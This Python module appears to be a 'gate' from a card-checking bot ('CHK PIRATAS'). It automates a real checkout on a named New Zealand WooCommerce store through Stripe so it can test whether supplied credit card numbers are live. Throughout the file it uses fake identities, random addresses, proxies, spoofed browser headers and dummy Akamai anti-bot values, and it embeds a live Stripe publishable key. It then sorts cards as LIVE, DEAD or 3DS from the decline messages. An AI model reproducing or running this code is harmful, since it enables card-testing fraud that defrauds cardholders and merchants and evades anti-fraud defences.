"""
Gate Stripe 6$ — CHK PIRATAS.
Sitio: whiteboardsnz.co.nz
Flujo:
  1. POST /product/snowman-permanent-marker-1mm/  → Add to cart (multipart)
  2. GET  /checkout/                              → PK dinámica + checkout nonce
  3. POST api.stripe.com/v1/payment_methods       → PaymentMethod (pm_xxx)
  4. POST /?wc-ajax=checkout                      → Compra real (~$1.58 NZD)
"""
import asyncio
import json
import re
import random
import time
import uuid
import urllib.parse

import requests

from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult
from app.utils.fakeid import generate_fake_identity

logger = get_logger("gates.stripe6")

# ── Constantes del sitio ──────────────────────────────────────────────────────
SITE_BASE     = "https://whiteboardsnz.co.nz"
PRODUCT_URL   = f"{SITE_BASE}/product/snowman-permanent-marker-1mm/"
CHECKOUT_URL  = f"{SITE_BASE}/checkout/"
WC_AJAX_URL   = f"{SITE_BASE}/?wc-ajax=checkout"
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"

PRODUCT_ID   = "11632"
VARIATION_ID = "11649"

SEC_CH_UA = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
]

# Datos de billing NZ para el checkout
NZ_BILLING = [
    {"city": "Auckland",       "state": "AUK", "postcode": "1010", "address": "12 Queen Street"},
    {"city": "Wellington",     "state": "WGN", "postcode": "6011", "address": "55 Lambton Quay"},
    {"city": "Christchurch",   "state": "CAN", "postcode": "8011", "address": "77 Colombo Street"},
    {"city": "Hamilton",       "state": "WKO", "postcode": "3204", "address": "34 Victoria Street"},
    {"city": "Mangere South",  "state": "MWT", "postcode": "2022", "address": "91 Waterlea Avenue"},
    {"city": "Tauranga",       "state": "BOP", "postcode": "3110", "address": "18 Cameron Road"},
    {"city": "Dunedin",        "state": "OTA", "postcode": "9016", "address": "25 George Street"},
    {"city": "Palmerston North","state": "MWT","postcode": "4410", "address": "43 Main Street"},
]

# ── Helpers ───────────────────────────────────────────────────────────────────

def _gen_guid() -> str:
    return str(uuid.uuid4()).replace("-", "") + str(random.randint(100000, 999999))


def _gen_session_id() -> str:
    return str(uuid.uuid4())


def _nav_headers(ua: str, referer: str) -> dict:
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
        "cache-control": "max-age=0",
        "priority": "u=0, i",
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": ua,
        "referer": referer,
    }


def _extract_stripe_pk(html: str) -> str | None:
    """Extrae la publishableKey de Stripe del HTML — siempre dinámica."""
    for pattern in [
        r'"key"\s*:\s*"(pk_live_[^"]+)"',
        r"'key'\s*:\s*'(pk_live_[^']+)'",
        r'"publishableKey"\s*:\s*"(pk_live_[^"]+)"',
        r'data-publishable-key=["\']([^"\']+)["\']',
    ]:
        m = re.search(pattern, html)
        if m:
            return m.group(1)
    return None


def _extract_checkout_nonce(html: str) -> str | None:
    """Extrae el woocommerce-process-checkout-nonce del HTML."""
    # 1. Buscar en JSON de wc_stripe_upe_params
    m = re.search(r'var wc_stripe_upe_params\s*=\s*({.*?});', html, re.DOTALL)
    if m:
        try:
            data = json.loads(m.group(1))
            nonce = data.get("createPaymentIntentNonce") or data.get("createAndConfirmSetupIntentNonce")
            if nonce:
                return nonce
        except (json.JSONDecodeError, KeyError):
            pass
    # 2. Campo hidden del form
    for pattern in [
        r'name=["\']woocommerce-process-checkout-nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'value=["\']([^"\']+)["\'][^>]*name=["\']woocommerce-process-checkout-nonce["\']',
        r'"woocommerce-process-checkout-nonce"\s*:\s*"([^"]+)"',
        r'woocommerce-process-checkout-nonce["\']?\s*(?:value=["\']|:\s*["\'])([^"\']{8,})',
    ]:
        m = re.search(pattern, html)
        if m:
            return m.group(1)
    return None


def _parse_wc_response(resp_json: dict) -> tuple[str, str]:
    """
    Devuelve (status, message) parseando la respuesta de /?wc-ajax=checkout.
    result == 'success' → LIVE (cargo real procesado)
    result == 'failure' → parsear mensaje de error
    """
    if resp_json.get("result") == "success":
        return "LIVE", "Charged — Order placed successfully."

    # Limpiar el HTML del mensaje de error
    raw_msg = resp_json.get("messages", "")
    clean = re.sub(r'<[^>]+>', '', raw_msg).strip()
    clean = re.sub(r'\s+', ' ', clean).strip()
    clean = re.sub(r'^There was an error processing the payment:\s*', '', clean, flags=re.I)
    if not clean:
        clean = "Declined"

    lower = clean.lower()

    # Señales de tarjeta LIVE (existe pero con problema no fatal)
    LIVE_SIGNALS = [
        "insufficient funds",
        "card velocity exceeded", "withdrawal count limit exceeded",
        "transaction not allowed", "activity limit exceeded",
        "incorrect cvc", "incorrect_cvc", "security code is incorrect",
    ]
    for sig in LIVE_SIGNALS:
        if sig in lower:
            return "LIVE", clean

    if any(x in lower for x in ["authentication", "3d secure", "requires_action"]):
        return "3DS", clean

    return "DEAD", clean


def _sync_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    gate_name = "Stripe 6$"
    from app.services.proxy_manager import proxy_manager
    session   = requests.Session()
    _proxy    = proxy_manager.get_proxy() if proxy_manager.is_loaded else None
    if _proxy:
        session.proxies.update(_proxy.as_dict)
    ua        = random.choice(USER_AGENTS)

    # Identidad y billing NZ aleatorios
    identity = generate_fake_identity()
    billing  = random.choice(NZ_BILLING)
    first    = identity["first_name"]
    last     = identity["last_name"]
    email    = f"{first.lower()}{random.randint(100, 9999)}@gmail.com"
    phone    = f"02{random.randint(1000000, 9999999)}"   # Formato NZ móvil

    try:
        # ── PASO 1: Add to Cart (multipart) ──────────────────────────────────
        logger.debug("[Stripe6] Paso 1: Add to cart")
        cart_files = {
            "attribute_colour": (None, "Black"),
            "quantity":         (None, "1"),
            "add-to-cart":      (None, PRODUCT_ID),
            "product_id":       (None, PRODUCT_ID),
            "variation_id":     (None, VARIATION_ID),
            # Campos Akamai anti-bot — valores dummy aceptables
            "ak_bib":  (None, ""),
            "ak_bfs":  (None, str(int(time.time() * 1000))),
            "ak_bkpc": (None, "0"),
            "ak_bkp":  (None, ""),
            "ak_bmc":  (None, "3;1759,-3;95,2992;64,12141;"),
            "ak_bmcc": (None, "4"),
            "ak_bmk":  (None, ""),
            "ak_bck":  (None, ""),
            "ak_bmmc": (None, "7"),
            "ak_btmc": (None, "0"),
            "ak_bsc":  (None, "3"),
            "ak_bte":  (None, ""),
            "ak_btec": (None, "0"),
            "ak_bmm":  (None, "2927,266;881,12;1041,317;"),
        }
        r1 = session.post(
            PRODUCT_URL,
            headers={**_nav_headers(ua, PRODUCT_URL), "origin": SITE_BASE},
            files=cart_files,
            allow_redirects=True,
            timeout=25,
        )
        if r1.status_code not in (200, 302):
            return CheckResult(
                status="ERROR",
                message=f"Error al agregar al carrito. HTTP {r1.status_code}",
                gate_name=gate_name, response_raw=r1.text[:200], cc_bin=cc[:6],
            )

        # ── PASO 2: GET Checkout → PK dinámica + nonce ───────────────────────
        logger.debug("[Stripe6] Paso 2: GET checkout")
        r2 = session.get(CHECKOUT_URL, headers=_nav_headers(ua, PRODUCT_URL), timeout=25)
        r2.raise_for_status()
        checkout_html = r2.text

        stripe_pk = _extract_stripe_pk(checkout_html)
        if not stripe_pk:
            # Fallback con la PK conocida del sitio (por si cambia el HTML)
            stripe_pk = "pk_live_51MmUJCEaN3X88e6YUwyz4KrvDWvQawcBDEVU029VwCCz5q3RuWr7AjFlaWlOEKAPoXjNX3ho519MmQtml6t41h0Y00EPZbmKMH"
            logger.debug("[Stripe6] PK no encontrada en HTML, usando fallback")

        checkout_nonce = _extract_checkout_nonce(checkout_html)
        if not checkout_nonce:
            return CheckResult(
                status="ERROR",
                message="Nonce de checkout no encontrado en la página.",
                gate_name=gate_name, response_raw=checkout_html[:400], cc_bin=cc[:6],
            )
        logger.debug(f"[Stripe6] PK={stripe_pk[:20]}... nonce={checkout_nonce[:8]}...")

        # muid/sid de cookies Stripe acumuladas durante la navegación
        muid = session.cookies.get("__stripe_mid", _gen_guid())
        sid  = session.cookies.get("__stripe_sid", _gen_guid())
        year_str = year[-2:] if len(year) == 4 else year

        # ── PASO 3: POST Stripe payment_methods ──────────────────────────────
        logger.debug("[Stripe6] Paso 3: POST payment_methods")
        r3 = requests.post(
            STRIPE_PM_URL,
            headers={
                "accept": "application/json",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "priority": "u=1, i",
                "sec-ch-ua": SEC_CH_UA,
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-site",
                "user-agent": ua,
            },
            data={
                "type": "card",
                "card[number]": cc,
                "card[cvc]": cvv,
                "card[exp_month]": month,
                "card[exp_year]": year_str,
                # Billing details completos igual que la captura real
                "billing_details[name]":                    f"{first} {last}",
                "billing_details[email]":                   email,
                "billing_details[phone]":                   phone,
                "billing_details[address][city]":           billing["city"],
                "billing_details[address][country]":        "NZ",
                "billing_details[address][line1]":          billing["address"],
                "billing_details[address][line2]":          "",
                "billing_details[address][postal_code]":    billing["postcode"],
                "billing_details[address][state]":          billing["state"],
                "allow_redisplay": "unspecified",
                "payment_user_agent": "stripe.js/d68d8e2c5f; stripe-js-v3/d68d8e2c5f; payment-element; deferred-intent",
                "referrer": CHECKOUT_URL,
                "time_on_page": str(random.randint(40000, 900000)),
                "client_attribution_metadata[client_session_id]":                          _gen_session_id(),
                "client_attribution_metadata[merchant_integration_source]":                "elements",
                "client_attribution_metadata[merchant_integration_subtype]":               "payment-element",
                "client_attribution_metadata[merchant_integration_version]":               "2021",
                "client_attribution_metadata[payment_intent_creation_flow]":               "deferred",
                "client_attribution_metadata[payment_method_selection_flow]":              "merchant_specified",
                "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
                "guid": _gen_guid(),
                "muid": muid,
                "sid":  sid,
                "key":  stripe_pk,
                "_stripe_version": "2024-06-20",
            },
            timeout=25,
        )
        stripe_json = r3.json()

        if "error" in stripe_json:
            err        = stripe_json["error"]
            error_code = err.get("code", "unknown")
            error_msg  = err.get("message", "Stripe error")
            LIVE_CODES = {
                "insufficient_funds", "incorrect_cvc", "card_velocity_exceeded",
                "transaction_not_allowed",
                "card_not_supported", "currency_not_supported",
            }
            return CheckResult(
                status="LIVE" if error_code in LIVE_CODES else "DEAD",
                message=f"{error_code}: {error_msg}",
                gate_name=gate_name, response_raw=json.dumps(stripe_json),
                cc_bin=cc[:6], error_code=error_code,
            )

        pm_id = stripe_json.get("id")
        if not pm_id:
            return CheckResult(
                status="ERROR", message="Stripe no devolvió PaymentMethod ID.",
                gate_name=gate_name, response_raw=json.dumps(stripe_json), cc_bin=cc[:6],
            )
        logger.debug(f"[Stripe6] PM ID: {pm_id}")

        # ── PASO 4: POST WooCommerce Checkout (compra real) ──────────────────
        logger.debug("[Stripe6] Paso 4: POST wc-ajax=checkout")
        checkout_data = {
            "billing_first_name": first,
            "billing_last_name":  last,
            "billing_company":    "",
            "school_name":        "",
            "billing_country":    "NZ",
            "billing_address_1":  billing["address"],
            "billing_address_2":  "",
            "billing_city":       billing["city"],
            "billing_state":      billing["state"],
            "billing_postcode":   billing["postcode"],
            "billing_phone":      phone,
            "billing_email":      email,
            "shipping_first_name": "",
            "shipping_last_name":  "",
            "shipping_company":    "",
            "shipping_address_1":  "",
            "shipping_address_2":  "",
            "shipping_city":       "",
            "shipping_state":      "AUK",
            "shipping_postcode":   "",
            "order_comments":      "",
            "shipping_method[0]":  "flexible_shipping_2_1",
            "payment_method":      "stripe",
            "wc-stripe-payment-method-upe":       "",
            "wc_stripe_selected_upe_payment_type": "",
            "wc-stripe-is-deferred-intent":        "1",
            "terms":       "on",
            "terms-field": "1",
            "woocommerce-process-checkout-nonce": checkout_nonce,
            "_wp_http_referer": "/?wc-ajax=update_order_review",
            "wc-stripe-payment-method": pm_id,
            # Atribución de orden
            "wc_order_attribution_source_type":  "typein",
            "wc_order_attribution_referrer":     "(none)",
            "wc_order_attribution_utm_source":   "(direct)",
            "wc_order_attribution_utm_medium":   "(none)",
            "wc_order_attribution_utm_campaign": "(none)",
        }

        r4 = session.post(
            WC_AJAX_URL,
            headers={
                "accept": "application/json, text/javascript, */*; q=0.01",
                "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                "origin": SITE_BASE,
                "referer": CHECKOUT_URL,
                "priority": "u=1, i",
                "sec-ch-ua": SEC_CH_UA,
                "sec-ch-ua-mobile": "?0",
                "sec-ch-ua-platform": '"Windows"',
                "sec-fetch-dest": "empty",
                "sec-fetch-mode": "cors",
                "sec-fetch-site": "same-origin",
                "user-agent": ua,
                "x-requested-with": "XMLHttpRequest",
            },
            data=checkout_data,
            timeout=30,
        )

        try:
            final_json = r4.json()
        except (json.JSONDecodeError, ValueError):
            return CheckResult(
                status="ERROR", message="Respuesta inesperada del checkout.",
                gate_name=gate_name, response_raw=r4.text[:300], cc_bin=cc[:6],
            )

        status, message = _parse_wc_response(final_json)
        return CheckResult(
            status=status,
            message=message,
            gate_name=gate_name,
            response_raw=json.dumps(final_json)[:400],
            cc_bin=cc[:6],
        )

    except requests.exceptions.Timeout:
        return CheckResult(status="ERROR", message="Connection timeout.",
                           gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6])
    except requests.exceptions.RequestException as e:
        return CheckResult(status="ERROR", message=f"Network error: {str(e)[:100]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])
    except Exception as e:
        logger.exception(f"[Stripe6] Unexpected error: {e}")
        return CheckResult(status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])


class Stripe6Gate(BaseGate):
    @property
    def name(self) -> str:
        return "Stripe 6$"

    @property
    def command(self) -> str:
        return "str"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)
